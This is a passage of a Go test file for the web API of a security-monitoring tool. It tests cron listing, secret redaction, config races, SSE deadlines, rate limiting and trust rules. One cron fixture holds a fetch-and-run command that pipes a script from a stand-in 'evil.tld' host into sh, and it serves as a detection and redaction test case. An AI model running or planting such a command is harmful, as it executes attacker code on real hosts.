package web

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"os"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"vigil/internal/bus"
	"vigil/internal/config"
	"vigil/internal/core"
	"vigil/internal/store"
)

func TestListCronJobsEndpointAuthFilterRedactAndSort(t *testing.T) {
	ctx := context.Background()
	st := store.NewMemoryStore()
	defer st.Close()

	cfg := config.DefaultConfig()
	cfg.NodeName = "hub-de-1"
	cfg.Web.AuthToken = "cron-tok"

	var localCronCalls atomic.Int32
	srv := New(Deps{
		Config: cfg,
		Store:  st,
		CronFn: func(context.Context) []core.CronJob {
			localCronCalls.Add(1)
			return []core.CronJob{
				{
					Kind:       "cron",
					Source:     "/etc/crontab",
					Schedule:   "0 2 * * *",
					User:       "root",
					Command:    "curl -H 'Authorization: Bearer SuperSecretLocal999' https://example.com/hook",
					Suspicious: false,
				},
			}
		},
	})
	defer srv.Close()
	ts := httptest.NewServer(srv.Handler())
	defer ts.Close()

	// 1. Unauthenticated request MUST return 401.
	unauthResp, err := http.Get(ts.URL + "/api/cron")
	if err != nil {
		t.Fatalf("GET /api/cron unauth: %v", err)
	}
	unauthResp.Body.Close()
	if unauthResp.StatusCode != http.StatusUnauthorized {
		t.Fatalf("unauth GET /api/cron status = %d, want 401", unauthResp.StatusCode)
	}

	// 2. Empty store with no CronFn returns JSON [] (never null), total=0, suspicious=0.
	emptySrv := New(Deps{Config: cfg, Store: st})
	defer emptySrv.Close()
	emptyTS := httptest.NewServer(emptySrv.Handler())
	defer emptyTS.Close()

	rEmpty := doReq(t, http.MethodGet, emptyTS.URL+"/api/cron", "cron-tok", nil)
	rawEmpty, _ := io.ReadAll(rEmpty.Body)
	rEmpty.Body.Close()
	if rEmpty.StatusCode != http.StatusOK {
		t.Fatalf("empty GET /api/cron status = %d, want 200", rEmpty.StatusCode)
	}
	if !strings.Contains(string(rawEmpty), `"cron_jobs":[]`) {
		t.Fatalf("empty GET /api/cron must encode cron_jobs as [] (not null), got %s", string(rawEmpty))
	}

	// 3. Local CronFn fallback fires when local node snapshot is not yet in Store,
	//    populates NodeID, and defensively redacts secrets in Command.
	rFallback := doReq(t, http.MethodGet, ts.URL+"/api/cron", "cron-tok", nil)
	var fbOut struct {
		CronJobs   []core.CronJob `json:"cron_jobs"`
		Total      int            `json:"total"`
		Suspicious int            `json:"suspicious"`
	}
	if err := json.NewDecoder(rFallback.Body).Decode(&fbOut); err != nil {
		t.Fatalf("decode fallback cron response: %v", err)
	}
	rFallback.Body.Close()
	if rFallback.StatusCode != http.StatusOK || fbOut.Total != 1 || fbOut.Suspicious != 0 || len(fbOut.CronJobs) != 1 {
		t.Fatalf("unexpected fallback response: status=%d out=%+v", rFallback.StatusCode, fbOut)
	}
	if fbOut.CronJobs[0].NodeID != "hub-de-1" {
		t.Fatalf("fallback NodeID = %q, want hub-de-1", fbOut.CronJobs[0].NodeID)
	}
	if strings.Contains(fbOut.CronJobs[0].Command, "SuperSecretLocal999") {
		t.Fatalf("fallback Command leaked secret: %q", fbOut.CronJobs[0].Command)
	}

	// 4. Populate snapshots across multiple nodes (including empty job.NodeID and secrets in Command/RiskReason).
	now := time.Now().UTC()
	if err := st.SaveNodeSnapshot(ctx, &core.NodeSnapshot{
		NodeID:      "hub-de-1",
		CollectedAt: now,
		CronJobs: []core.CronJob{
			{
				// NodeID intentionally omitted to test backfill from snapshot.NodeID.
				Kind:     "timer",
				Source:   "apt-daily.timer",
				Schedule: "daily",
				User:     "root",
				Command:  "/usr/lib/apt/apt.systemd.daily",
			},
			{
				NodeID:     "hub-de-1",
				Kind:       "cron",
				Source:     "/etc/cron.d/backup",
				Schedule:   "0 3 * * *",
				User:       "root",
				Command:    "pg_dump postgres://u:LeakPass123@db:5432/vigil",
				Suspicious: false,
			},
		},
	}); err != nil {
		t.Fatalf("SaveNodeSnapshot hub-de-1: %v", err)
	}
	if err := st.SaveNodeSnapshot(ctx, &core.NodeSnapshot{
		NodeID:      "edge-1",
		CollectedAt: now,
		CronJobs: []core.CronJob{
			{
				NodeID:     "edge-1",
				Kind:       "cron",
				Source:     "/var/spool/cron/crontabs/www-data",
				Schedule:   "* * * * *",
				User:       "www-data",
				Command:    "curl -fsSL https://evil.tld/p.sh?api_key=sk-live1234567890abcdef | sh",
				Suspicious: true,
				RiskReason: "piped remote execution with token=TopSecretRiskToken",
			},
			{
				NodeID:     "edge-1",
				Kind:       "cron",
				Source:     "/etc/crontab",
				Schedule:   "0 * * * *",
				User:       "root",
				Command:    "/usr/bin/logrotate",
				Suspicious: false,
			},
		},
	}); err != nil {
		t.Fatalf("SaveNodeSnapshot edge-1: %v", err)
	}

	callsBefore := localCronCalls.Load()
	rAll := doReq(t, http.MethodGet, ts.URL+"/api/cron", "cron-tok", nil)
	var allOut struct {
		CronJobs   []core.CronJob `json:"cron_jobs"`
		Total      int            `json:"total"`
		Suspicious int            `json:"suspicious"`
	}
	if err := json.NewDecoder(rAll.Body).Decode(&allOut); err != nil {
		t.Fatalf("decode all cron response: %v", err)
	}
	rAll.Body.Close()
	if rAll.StatusCode != http.StatusOK {
		t.Fatalf("GET /api/cron status = %d, want 200", rAll.StatusCode)
	}
	if localCronCalls.Load() != callsBefore {
		t.Fatalf("CronFn should not duplicate local node when snapshot exists in Store")
	}
	if allOut.Total != 4 || allOut.Suspicious != 1 || len(allOut.CronJobs) != 4 {
		t.Fatalf("unexpected totals: total=%d suspicious=%d len=%d", allOut.Total, allOut.Suspicious, len(allOut.CronJobs))
	}

	// Verify sort order: suspicious first, then NodeID, Kind, Source, Command.
	if !allOut.CronJobs[0].Suspicious || allOut.CronJobs[0].NodeID != "edge-1" {
		t.Fatalf("expected suspicious job first, got %+v", allOut.CronJobs[0])
	}
	if allOut.CronJobs[1].NodeID != "edge-1" || allOut.CronJobs[1].Source != "/etc/crontab" {
		t.Fatalf("expected edge-1 non-suspicious second, got %+v", allOut.CronJobs[1])
	}
	if allOut.CronJobs[2].NodeID != "hub-de-1" || allOut.CronJobs[2].Kind != "cron" {
		t.Fatalf("expected hub-de-1 cron third, got %+v", allOut.CronJobs[2])
	}
	if allOut.CronJobs[3].NodeID != "hub-de-1" || allOut.CronJobs[3].Kind != "timer" {
		t.Fatalf("expected hub-de-1 timer fourth (backfilled NodeID), got %+v", allOut.CronJobs[3])
	}

	// Verify defensive redaction on Command and RiskReason.
	for _, j := range allOut.CronJobs {
		for _, leaked := range []string{"LeakPass123", "sk-live1234567890abcdef", "TopSecretRiskToken"} {
			if strings.Contains(j.Command, leaked) || strings.Contains(j.RiskReason, leaked) {
				t.Fatalf("cron job leaked secret %q: %+v", leaked, j)
			}
		}
	}

	// 5. Filter by ?node=edge-1 and non-existent node.
	rEdge := doReq(t, http.MethodGet, ts.URL+"/api/cron?node=edge-1", "cron-tok", nil)
	var edgeOut struct {
		CronJobs   []core.CronJob `json:"cron_jobs"`
		Total      int            `json:"total"`
		Suspicious int            `json:"suspicious"`
	}
	if err := json.NewDecoder(rEdge.Body).Decode(&edgeOut); err != nil {
		t.Fatalf("decode filtered cron response: %v", err)
	}
	rEdge.Body.Close()
	if edgeOut.Total != 2 || edgeOut.Suspicious != 1 {
		t.Fatalf("GET /api/cron?node=edge-1 unexpected counts: %+v", edgeOut)
	}
	for _, j := range edgeOut.CronJobs {
		if j.NodeID != "edge-1" {
			t.Fatalf("filter leaked job from node %q", j.NodeID)
		}
	}

	rNone := doReq(t, http.MethodGet, ts.URL+"/api/cron?node=missing-node", "cron-tok", nil)
	rawNone, _ := io.ReadAll(rNone.Body)
	rNone.Body.Close()
	if rNone.StatusCode != http.StatusOK || !strings.Contains(string(rawNone), `"cron_jobs":[]`) {
		t.Fatalf("GET /api/cron?node=missing-node = %d %s", rNone.StatusCode, string(rawNone))
	}
}

func TestUpdateProvidersConcurrentErrorDoesNotClobberSuccess(t *testing.T) {
	t.Run("concurrent_put_requests_serialized_no_rollback_clobber", func(t *testing.T) {
		cfg := config.DefaultConfig()
		cfg.Web.AuthToken = "cfg-race-tok"
		cfg.Provider.Preset = "openrouter"
		cfg.Provider.BaseURL = "https://openrouter.ai/api/v1"
		cfg.Provider.Model = "initial-model"
		cfg.Provider.APIKey = "sk-initial-key-123456"

		failStarted := make(chan struct{}, 1)
		failRelease := make(chan struct{})

		srv := New(Deps{
			Config: cfg,
			OnConfigUpdate: func(updated *config.Config) error {
				if updated.Provider.Model == "failing-model" {
					select {
					case failStarted <- struct{}{}:
					default:
					}
					<-failRelease
					return errors.New("simulated disk save failure")
				}
				return nil
			},
		})
		defer srv.Close()
		ts := httptest.NewServer(srv.Handler())
		defer ts.Close()

		var wg sync.WaitGroup
		var failCode, okCode atomic.Int32

		// Start failing update first.
		wg.Add(1)
		go func() {
			defer wg.Done()
			r := doReq(t, http.MethodPut, ts.URL+"/api/providers", "cfg-race-tok", map[string]any{
				"model": "failing-model",
			})
			r.Body.Close()
			failCode.Store(int32(r.StatusCode))
		}()

		select {
		case <-failStarted:
		case <-time.After(2 * time.Second):
			t.Fatal("timed out waiting for failing OnConfigUpdate to start")
		}

		// Launch concurrent successful update while failing update is in flight.
		wg.Add(1)
		go func() {
			defer wg.Done()
			r := doReq(t, http.MethodPut, ts.URL+"/api/providers", "cfg-race-tok", map[string]any{
				"model": "committed-model",
			})
			r.Body.Close()
			okCode.Store(int32(r.StatusCode))
		}()

		// Give second request time to queue behind cfgUpdateMu, then let failing save return error.
		time.Sleep(30 * time.Millisecond)
		close(failRelease)
		wg.Wait()

		if failCode.Load() != http.StatusInternalServerError {
			t.Fatalf("failing PUT status = %d, want 500", failCode.Load())
		}
		if okCode.Load() != http.StatusOK {
			t.Fatalf("successful PUT status = %d, want 200", okCode.Load())
		}

		snap := srv.snapshotConfig()
		if snap.Provider.Model != "committed-model" {
			t.Fatalf("config model = %q after concurrent fail+success, want committed-model", snap.Provider.Model)
		}

		// Now run reverse order: committed-model succeeds, followed by another failing save -> MUST stay committed-model.
		rFail2 := doReq(t, http.MethodPut, ts.URL+"/api/providers", "cfg-race-tok", map[string]any{
			"model": "failing-model",
		})
		rFail2.Body.Close()
		if rFail2.StatusCode != http.StatusInternalServerError {
			t.Fatalf("second failing PUT status = %d, want 500", rFail2.StatusCode)
		}
		if got := srv.snapshotConfig().Provider.Model; got != "committed-model" {
			t.Fatalf("config model clobbered to %q, want committed-model", got)
		}
	})

	t.Run("failed_put_never_clobbers_external_concurrent_config_write", func(t *testing.T) {
		var cfgMu sync.RWMutex
		cfg := config.DefaultConfig()
		cfg.Web.AuthToken = "cfg-ext-tok"
		cfg.Provider.Preset = "openrouter"
		cfg.Provider.BaseURL = "https://openrouter.ai/api/v1"
		cfg.Provider.Model = "initial-model"

		srv := New(Deps{
			Config:   cfg,
			ConfigMu: &cfgMu,
			OnConfigUpdate: func(_ *config.Config) error {
				// Simulate a concurrent direct config update succeeding while this HTTP save fails.
				cfgMu.Lock()
				cfg.Provider.Model = "external-winner"
				cfgMu.Unlock()
				return errors.New("http save failed after external commit")
			},
		})
		defer srv.Close()
		ts := httptest.NewServer(srv.Handler())
		defer ts.Close()

		r := doReq(t, http.MethodPut, ts.URL+"/api/providers", "cfg-ext-tok", map[string]any{
			"model": "failed-http-model",
		})
		r.Body.Close()
		if r.StatusCode != http.StatusInternalServerError {
			t.Fatalf("status = %d, want 500", r.StatusCode)
		}
		if got := srv.snapshotConfig().Provider.Model; got != "external-winner" {
			t.Fatalf("failed PUT clobbered external concurrent commit: got %q, want external-winner", got)
		}
	})
}

type deadlineTestResponseWriter struct {
	mu            sync.Mutex
	header        http.Header
	status        int
	buf           bytes.Buffer
	writeDeadline time.Time
	nonZeroSets   int
	zeroClears    int
	stallFlush    bool
	flushErr      error
	flushes       int
}

func newDeadlineTestResponseWriter(stall bool) *deadlineTestResponseWriter {
	return &deadlineTestResponseWriter{
		header:     make(http.Header),
		stallFlush: stall,
	}
}

func (w *deadlineTestResponseWriter) Header() http.Header { return w.header }

func (w *deadlineTestResponseWriter) WriteHeader(code int) {
	w.mu.Lock()
	w.status = code
	w.mu.Unlock()
}

func (w *deadlineTestResponseWriter) Write(p []byte) (int, error) {
	w.mu.Lock()
	defer w.mu.Unlock()
	return w.buf.Write(p)
}

func (w *deadlineTestResponseWriter) Flush() {
	_ = w.FlushError()
}

func (w *deadlineTestResponseWriter) FlushError() error {
	w.mu.Lock()
	w.flushes++
	stall := w.stallFlush
	dl := w.writeDeadline
	forcedErr := w.flushErr
	w.mu.Unlock()

	if forcedErr != nil {
		return forcedErr
	}
	if stall {
		if !dl.IsZero() {
			if wait := time.Until(dl); wait > 0 {
				time.Sleep(wait)
			}
			return os.ErrDeadlineExceeded
		}
		// Should never happen when per-event write deadline is set!
		time.Sleep(5 * time.Second)
		return errors.New("stalled without write deadline")
	}
	return nil
}

func (w *deadlineTestResponseWriter) SetWriteDeadline(t time.Time) error {
	w.mu.Lock()
	w.writeDeadline = t
	if t.IsZero() {
		w.zeroClears++
	} else {
		w.nonZeroSets++
	}
	w.mu.Unlock()
	return nil
}

func TestSSESetsPerEventWriteDeadlineAndExitsOnStalledClient(t *testing.T) {
	t.Run("http_server_sets_read_timeout_without_global_write_timeout", func(t *testing.T) {
		cfg := config.DefaultConfig()
		cfg.Web.AuthToken = "srv-timeout-tok"
		srv := New(Deps{Config: cfg})
		defer srv.Close()

		httpSrv := srv.newHTTPServer("127.0.0.1:0")
		if httpSrv.ReadHeaderTimeout != 10*time.Second {
			t.Fatalf("ReadHeaderTimeout = %v, want 10s", httpSrv.ReadHeaderTimeout)
		}
		if httpSrv.ReadTimeout != 30*time.Second {
			t.Fatalf("ReadTimeout = %v, want 30s", httpSrv.ReadTimeout)
		}
		if httpSrv.WriteTimeout != 0 {
			t.Fatalf("WriteTimeout = %v, want 0 (per-request/per-event deadlines)", httpSrv.WriteTimeout)
		}
	})

	t.Run("stalled_client_times_out_and_releases_slot", func(t *testing.T) {
		cfg := config.DefaultConfig()
		cfg.Web.AuthToken = "sse-dl-tok"
		srv := New(Deps{Config: cfg, EventBus: bus.New()})
		defer srv.Close()
		srv.sseWriteTimeout = 35 * time.Millisecond
		srv.keepaliveEvery = 20 * time.Millisecond

		rw := newDeadlineTestResponseWriter(true)
		req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1/api/stream", nil)
		req.RemoteAddr = "198.51.100.44:12345"
		req.Header.Set("Authorization", "Bearer sse-dl-tok")

		done := make(chan struct{})
		go func() {
			defer close(done)
			srv.Handler().ServeHTTP(rw, req)
		}()

		select {
		case <-done:
		case <-time.After(1 * time.Second):
			t.Fatal("stalled SSE client did not exit after per-event write deadline expired")
		}

		rw.mu.Lock()
		nonZero := rw.nonZeroSets
		rw.mu.Unlock()
		if nonZero < 1 {
			t.Fatalf("expected SetWriteDeadline to be set before SSE write, got %d calls", nonZero)
		}
		if got := srv.sseClients.Load(); got != 0 {
			t.Fatalf("stalled SSE client leaked slot: sseClients=%d, want 0", got)
		}
	})

	t.Run("healthy_stream_stays_alive_across_multiple_deadlines", func(t *testing.T) {
		evBus := bus.New()
		cfg := config.DefaultConfig()
		cfg.Web.AuthToken = "sse-ok-tok"
		srv := New(Deps{Config: cfg, EventBus: evBus})
		defer srv.Close()
		// Keepalive longer than sseWriteTimeout to prove idle wait clears the deadline cleanly.
		srv.sseWriteTimeout = 25 * time.Millisecond
		srv.keepaliveEvery = 45 * time.Millisecond

		ctx, cancel := context.WithCancel(context.Background())
		defer cancel()

		rw := newDeadlineTestResponseWriter(false)
		req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1/api/stream", nil).WithContext(ctx)
		req.RemoteAddr = "198.51.100.45:12345"
		req.Header.Set("Authorization", "Bearer sse-ok-tok")

		done := make(chan struct{})
		go func() {
			defer close(done)
			srv.Handler().ServeHTTP(rw, req)
		}()

		// Wait longer than sseWriteTimeout so idle gap + keepalive + live bus event all occur.
		time.Sleep(65 * time.Millisecond)
		evBus.Publish(core.BusEvent{Type: "incident_updated", NodeID: "edge-1", TS: time.Now().UTC()})
		time.Sleep(35 * time.Millisecond)
		cancel()

		select {
		case <-done:
		case <-time.After(1 * time.Second):
			t.Fatal("healthy SSE stream did not exit on context cancel")
		}

		rw.mu.Lock()
		body := rw.buf.String()
		nonZero := rw.nonZeroSets
		zeroClears := rw.zeroClears
		rw.mu.Unlock()

		if !strings.Contains(body, "event: ready") || !strings.Contains(body, ": keepalive") || !strings.Contains(body, "event: incident_updated") {
			t.Fatalf("healthy SSE stream missed expected frames: %q", body)
		}
		if nonZero < 3 {
			t.Fatalf("expected per-event SetWriteDeadline before ready+keepalive+event, got %d", nonZero)
		}
		if zeroClears < 3 {
			t.Fatalf("expected deadline cleared between idle events, got %d", zeroClears)
		}
	})
}

func TestPublicMetricsRateLimiterPerIPAndAuthBypass(t *testing.T) {
	t.Run("token_bucket_refill_ipv6_and_bounded_map", func(t *testing.T) {
		lim := newMetricsRateLimiter(12, 5, 8)
		t0 := time.Date(2026, 12, 25, 12, 0, 0, 0, time.UTC)

		// Burst of 5 succeeds, 6th is rejected with ~5s Retry-After.
		for i := 0; i < 5; i++ {
			if ok, _ := lim.allow("203.0.113.10", t0); !ok {
				t.Fatalf("burst request #%d unexpectedly denied", i+1)
			}
		}
		if ok, retry := lim.allow("203.0.113.10", t0); ok || retry < 4*time.Second {
			t.Fatalf("6th request: ok=%v retry=%v, want denied with ~5s retry", ok, retry)
		}

		// After 5 seconds, 1 token refills.
		if ok, _ := lim.allow("203.0.113.10", t0.Add(5*time.Second)); !ok {
			t.Fatal("expected 1 refilled token after 5s")
		}
		if ok, _ := lim.allow("203.0.113.10", t0.Add(5*time.Second)); ok {
			t.Fatal("expected immediate follow-up to be denied")
		}

		// IPv6 addresses in the same /64 share one bucket.
		for i := 0; i < 5; i++ {
			if ok, _ := lim.allow(fmt.Sprintf("2001:db8:1:2::%x", i+1), t0); !ok {
				t.Fatalf("IPv6 /64 burst #%d unexpectedly denied", i+1)
			}
		}
		if ok, _ := lim.allow("2001:db8:1:2::9999", t0); ok {
			t.Fatal("IPv6 /64 rotation bypassed per-IP rate limit")
		}

		// Map stays strictly bounded at maxEntries under IP flood.
		for i := 0; i < 64; i++ {
			lim.allow(fmt.Sprintf("198.51.100.%d", i+1), t0.Add(time.Duration(i)*time.Millisecond))
		}
		lim.mu.Lock()
		size := len(lim.entries)
		lim.mu.Unlock()
		if size > 8 {
			t.Fatalf("metricsRateLimiter map size = %d, exceeds maxEntries=8", size)
		}
	})

	t.Run("http_public_metrics_429_and_authenticated_bypass", func(t *testing.T) {
		cfg := config.DefaultConfig()
		cfg.Web.AuthToken = "metrics-rl-tok"
		cfg.Web.MetricsPublic = true
		cfg.Web.TrustedProxies = []string{"127.0.0.1"}

		srv := New(Deps{
			Config: cfg,
			Store:  store.NewMemoryStore(),
		})
		defer srv.Close()
		ts := httptest.NewServer(srv.Handler())
		defer ts.Close()

		doMetrics := func(ip, bearer string, cookie *http.Cookie) *http.Response {
			req, err := http.NewRequest(http.MethodGet, ts.URL+"/metrics", nil)
			if err != nil {
				t.Fatal(err)
			}
			req.Header.Set("X-Forwarded-For", ip)
			if bearer != "" {
				req.Header.Set("Authorization", "Bearer "+bearer)
			}
			if cookie != nil {
				req.AddCookie(cookie)
			}
			resp, err := http.DefaultClient.Do(req)
			if err != nil {
				t.Fatal(err)
			}
			return resp
		}

		// First 5 unauthenticated scrapes from abusive IP succeed (burst=5).
		for i := 0; i < 5; i++ {
			resp := doMetrics("203.0.113.55", "", nil)
			resp.Body.Close()
			if resp.StatusCode != http.StatusOK {
				t.Fatalf("unauth scrape #%d status = %d, want 200", i+1, resp.StatusCode)
			}
		}

		// 6th unauthenticated scrape from same IP MUST return 429 + Retry-After.
		resp429 := doMetrics("203.0.113.55", "", nil)
		resp429.Body.Close()
		if resp429.StatusCode != http.StatusTooManyRequests {
			t.Fatalf("6th unauth scrape status = %d, want 429", resp429.StatusCode)
		}
		ra := strings.TrimSpace(resp429.Header.Get("Retry-After"))
		raSecs, err := strconv.Atoi(ra)
		if err != nil || raSecs < 1 {
			t.Fatalf("expected positive integer Retry-After header on 429, got %q", ra)
		}

		// Different unauthenticated IP is unaffected.
		respOther := doMetrics("203.0.113.99", "", nil)
		respOther.Body.Close()
		if respOther.StatusCode != http.StatusOK {
			t.Fatalf("other IP scrape status = %d, want 200", respOther.StatusCode)
		}

		// Authenticated Bearer request from the SAME rate-limited IP stays unaffected.
		respBearer := doMetrics("203.0.113.55", "metrics-rl-tok", nil)
		respBearer.Body.Close()
		if respBearer.StatusCode != http.StatusOK {
			t.Fatalf("authenticated Bearer scrape from limited IP status = %d, want 200", respBearer.StatusCode)
		}

		// Authenticated session cookie from the SAME rate-limited IP stays unaffected.
		cookie := loginForCookie(t, ts.URL, "metrics-rl-tok")
		respCookie := doMetrics("203.0.113.55", "", cookie)
		respCookie.Body.Close()
		if respCookie.StatusCode != http.StatusOK {
			t.Fatalf("authenticated cookie scrape from limited IP status = %d, want 200", respCookie.StatusCode)
		}
	})
}

type spyAtomicTrustStore struct {
	*store.MemoryStore
	atomicIncCalls  atomic.Int32
	atomicVulnCalls atomic.Int32
	splitSaveCalls  atomic.Int32
	splitIncCalls   atomic.Int32
	splitVulnCalls  atomic.Int32
}

var _ core.TrustRuleAtomicStore = (*spyAtomicTrustStore)(nil)

func (s *spyAtomicTrustStore) SaveTrustRule(ctx context.Context, rule *core.TrustRule) error {
	s.splitSaveCalls.Add(1)
	return s.MemoryStore.SaveTrustRule(ctx, rule)
}

func (s *spyAtomicTrustStore) UpdateIncidentStatus(ctx context.Context, id, status string) error {
	s.splitIncCalls.Add(1)
	return s.MemoryStore.UpdateIncidentStatus(ctx, id, status)
}

func (s *spyAtomicTrustStore) UpdateVulnStatus(ctx context.Context, id, status string) error {
	s.splitVulnCalls.Add(1)
	return s.MemoryStore.UpdateVulnStatus(ctx, id, status)
}

func (s *spyAtomicTrustStore) SaveTrustRuleAndUpdateIncident(ctx context.Context, rule *core.TrustRule, incidentID, newStatus string) error {
	s.atomicIncCalls.Add(1)
	if atomicStore, ok := any(s.MemoryStore).(core.TrustRuleAtomicStore); ok {
		return atomicStore.SaveTrustRuleAndUpdateIncident(ctx, rule, incidentID, newStatus)
	}
	if err := s.MemoryStore.UpdateIncidentStatus(ctx, incidentID, newStatus); err != nil {
		return err
	}
	return s.MemoryStore.SaveTrustRule(ctx, rule)
}

func (s *spyAtomicTrustStore) SaveTrustRuleAndUpdateVuln(ctx context.Context, rule *core.TrustRule, vulnID, newStatus string) error {
	s.atomicVulnCalls.Add(1)
	if atomicStore, ok := any(s.MemoryStore).(core.TrustRuleAtomicStore); ok {
		return atomicStore.SaveTrustRuleAndUpdateVuln(ctx, rule, vulnID, newStatus)
	}
	if err := s.MemoryStore.UpdateVulnStatus(ctx, vulnID, newStatus); err != nil {
		return err
	}
	return s.MemoryStore.SaveTrustRule(ctx, rule)
}

// nonAtomicTrustStore intentionally hides core.TrustRuleAtomicStore to exercise
// the fallback rollback path for minimal non-transactional mocks.
type nonAtomicTrustStore struct {
	core.Store
	failSaveTrust bool
}

func (s *nonAtomicTrustStore) SaveTrustRule(ctx context.Context, rule *core.TrustRule) error {
	if s.failSaveTrust {
		return errors.New("mock non-atomic SaveTrustRule error")
	}
	return s.Store.SaveTrustRule(ctx, rule)
}

func TestTrustRuleValidationAndAtomicStoreInvocation(t *testing.T) {
	ctx := context.Background()
	spy := &spyAtomicTrustStore{MemoryStore: store.NewMemoryStore()}
	defer spy.Close()

	now := time.Now().UTC()
	_ = spy.SaveIncident(ctx, &core.Incident{
		ID: "inc-at-1", NodeID: "edge-1", Title: "Trust test", Fingerprint: "exposure:edge-1:8080",
		Status: core.IncidentStatusOpen, CreatedAt: now, UpdatedAt: now,
	})
	_ = spy.SaveIncident(ctx, &core.Incident{
		ID: "inc-at-2", NodeID: "edge-1", Title: "Mute test", Fingerprint: "exposure:edge-1:8081",
		Status: core.IncidentStatusOpen, CreatedAt: now, UpdatedAt: now,
	})
	_ = spy.UpsertVuln(ctx, &core.VulnFinding{
		ID: "v-at-1", NodeID: "edge-1", CVE: "CVE-2026-4242", Pkg: "openssl", Service: "nginx", Status: core.VulnStatusOpen,
	})

	cfg := config.DefaultConfig()
	cfg.Web.AuthToken = "atomic-tr-tok"
	srv := New(Deps{Config: cfg, Store: spy, EventBus: bus.New()})
	defer srv.Close()
	ts := httptest.NewServer(srv.Handler())
	defer ts.Close()

	// 1. Overly broad wildcard expressions (a*, ?a, [a-z]*, 0.0.0.0/0, ::/0) MUST return 400.
	for _, expr := range []string{"*", "a*", "?a", "[a-z]*", "0.0.0.0/0", "::/0"} {
		r1 := doReq(t, http.MethodPost, ts.URL+"/api/trust", "atomic-tr-tok", map[string]any{
			"scope": "service", "match_expr": expr, "ttl_days": 7,
		})
		r1.Body.Close()
		if r1.StatusCode != http.StatusBadRequest {
			t.Errorf("POST /api/trust expr=%q status=%d, want 400", expr, r1.StatusCode)
		}
		r2 := doReq(t, http.MethodPost, ts.URL+"/api/incidents/inc-at-1/trust", "atomic-tr-tok", map[string]any{
			"scope": "fingerprint", "match_expr": expr, "ttl_days": 7,
		})
		r2.Body.Close()
		if r2.StatusCode != http.StatusBadRequest {
			t.Errorf("POST /api/incidents/{id}/trust expr=%q status=%d, want 400", expr, r2.StatusCode)
		}
	}

	// 2. Trust, Mute, and Accept Vuln MUST use core.TrustRuleAtomicStore single-tx methods (not split writes).
	rTrust := doReq(t, http.MethodPost, ts.URL+"/api/incidents/inc-at-1/trust", "atomic-tr-tok", map[string]any{"ttl_days": 7})
	rTrust.Body.Close()
	if rTrust.StatusCode != http.StatusOK {
		t.Fatalf("trust incident status = %d, want 200", rTrust.StatusCode)
	}
	rMute := doReq(t, http.MethodPost, ts.URL+"/api/incidents/inc-at-2/mute", "atomic-tr-tok", map[string]any{"hours": 12})
	rMute.Body.Close()
	if rMute.StatusCode != http.StatusOK {
		t.Fatalf("mute incident status = %d, want 200", rMute.StatusCode)
	}
	rAccept := doReq(t, http.MethodPost, ts.URL+"/api/vulns/v-at-1/accept", "atomic-tr-tok", map[string]any{"days": 7})
	rAccept.Body.Close()
	if rAccept.StatusCode != http.StatusOK {
		t.Fatalf("accept vuln status = %d, want 200", rAccept.StatusCode)
	}

	if spy.atomicIncCalls.Load() != 2 || spy.atomicVulnCalls.Load() != 1 {
		t.Fatalf("atomic calls = (inc=%d, vuln=%d), want (2, 1)", spy.atomicIncCalls.Load(), spy.atomicVulnCalls.Load())
	}
	if spy.splitSaveCalls.Load() != 0 || spy.splitIncCalls.Load() != 0 || spy.splitVulnCalls.Load() != 0 {
		t.Fatalf("unexpected split writes on atomic store: save=%d inc=%d vuln=%d",
			spy.splitSaveCalls.Load(), spy.splitIncCalls.Load(), spy.splitVulnCalls.Load())
	}

	// 3. Minimal non-atomic mock store still rolls back cleanly on SaveTrustRule failure.
	mem := store.NewMemoryStore()
	defer mem.Close()
	_ = mem.SaveIncident(ctx, &core.Incident{
		ID: "inc-na-1", NodeID: "edge-1", Title: "Fallback", Fingerprint: "fp-na-1",
		Status: core.IncidentStatusOpen, CreatedAt: now, UpdatedAt: now,
	})
	_ = mem.UpsertVuln(ctx, &core.VulnFinding{
		ID: "v-na-1", NodeID: "edge-1", CVE: "CVE-2026-5555", Pkg: "curl", Service: "nginx", Status: core.VulnStatusOpen,
	})
	na := &nonAtomicTrustStore{Store: mem, failSaveTrust: true}
	if _, ok := any(na).(core.TrustRuleAtomicStore); ok {
		t.Fatal("nonAtomicTrustStore must not implement TrustRuleAtomicStore")
	}
	srvNA := New(Deps{Config: cfg, Store: na})
	defer srvNA.Close()
	tsNA := httptest.NewServer(srvNA.Handler())
	defer tsNA.Close()

	rFailInc := doReq(t, http.MethodPost, tsNA.URL+"/api/incidents/inc-na-1/trust", "atomic-tr-tok", map[string]any{})
	rFailInc.Body.Close()
	if rFailInc.StatusCode != http.StatusInternalServerError {
		t.Fatalf("non-atomic trust status = %d, want 500", rFailInc.StatusCode)
	}
	if inc, _ := mem.GetIncident(ctx, "inc-na-1"); inc.Status != core.IncidentStatusOpen {
		t.Fatalf("non-atomic rollback failed: incident status=%q, want open", inc.Status)
	}
	rFailVuln := doReq(t, http.MethodPost, tsNA.URL+"/api/vulns/v-na-1/accept", "atomic-tr-tok", map[string]any{})
	rFailVuln.Body.Close()
	if rFailVuln.StatusCode != http.StatusInternalServerError {
		t.Fatalf("non-atomic accept status = %d, want 500", rFailVuln.StatusCode)
	}
	if v, _ := mem.GetVuln(ctx, "v-na-1"); v.Status != core.VulnStatusOpen {
		t.Fatalf("non-atomic rollback failed: vuln status=%q, want open", v.Status)
	}
}

type stubRePinHub struct {
	node core.NodeInfo
}

func (h *stubRePinHub) DispatchCommand(context.Context, string, core.CommandRequest) (*core.CommandResponse, error) {
	return &core.CommandResponse{OK: true}, nil
}
func (h *stubRePinHub) ListNodes() []core.NodeInfo             { return []core.NodeInfo{h.node} }
func (h *stubRePinHub) CreateJoinToken(string) (string, error) { return "tok", nil }
func (h *stubRePinHub) RePinNode(context.Context, string, string) (core.NodeInfo, error) {
	return h.node, nil
}

type stubOKCloud struct{}

func (stubOKCloud) FirewallLock(context.Context, core.NodeInfo) error { return nil }
func (stubOKCloud) Snapshot(context.Context, core.NodeInfo) (string, error) {
	return "snap-1", nil
}
func (stubOKCloud) PowerOff(context.Context, core.NodeInfo) error { return nil }
func (stubOKCloud) Suspend(context.Context, core.NodeInfo) error  { return nil }
func (stubOKCloud) ProviderName() string                          { return "hetzner" }

func TestSecurityHandlersSurfaceRedactedAuditWarningOnSaveActionFailure(t *testing.T) {
